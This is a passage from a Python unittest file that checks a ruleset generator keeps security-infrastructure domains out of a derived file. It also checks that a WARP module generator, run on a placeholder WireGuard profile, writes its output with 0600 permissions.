                ln.strip().lower().lstrip(".")
                for ln in derived_file.read_text(encoding="utf-8").splitlines()
                if ln.strip() and not ln.startswith("#")
            }
            for dom in sec_infra:
                self.assertNotIn(dom, lines, f"Security infra domain {dom} leaked into {derived_file.name}")

    def test_gen_warp_module_writes_0600_file(self) -> None:
        import os
        import stat
        import subprocess
        import sys

        wgcf_sample = (
            "[Interface]\n"
            "PrivateKey = AQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQE=\n"
            "Address = 172.16.0.2/32, 2606:4700:110::2/128\n"
            "DNS = 1.1.1.1\n"
            "MTU = 1280\n"
            "[Peer]\n"
            "PublicKey = bmXOC+F1FxEMF9dyiK2H5/1SUtzH0JuVo51h2wPfgyo=\n"
            "AllowedIPs = 0.0.0.0/0, ::/0\n"
            "Endpoint = engage.cloudflareclient.com:2408\n"
        )
        with tempfile.TemporaryDirectory(prefix="test-warp-perm-") as tmp:
            wgcf_path = Path(tmp) / "wgcf-profile.conf"
            out_path = Path(tmp) / "CloudflareWARP-Test.sgmodule"
            wgcf_path.write_text(wgcf_sample, encoding="utf-8")
            # Pre-create with permissive mode to verify fchmod tightens existing files too
            out_path.write_text("stale", encoding="utf-8")
            os.chmod(out_path, 0o644)
            res = subprocess.run(
                [sys.executable, str(TOOLS_DIR / "gen_warp_module.py"), "--from-wgcf", str(wgcf_path), "-o", str(out_path)],
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(res.returncode, 0, res.stderr)
            mode = stat.S_IMODE(out_path.stat().st_mode)
            self.assertEqual(mode, 0o600, f"Expected 0o600, got {oct(mode)}")


if __name__ == "__main__":
    unittest.main(verbosity=2)


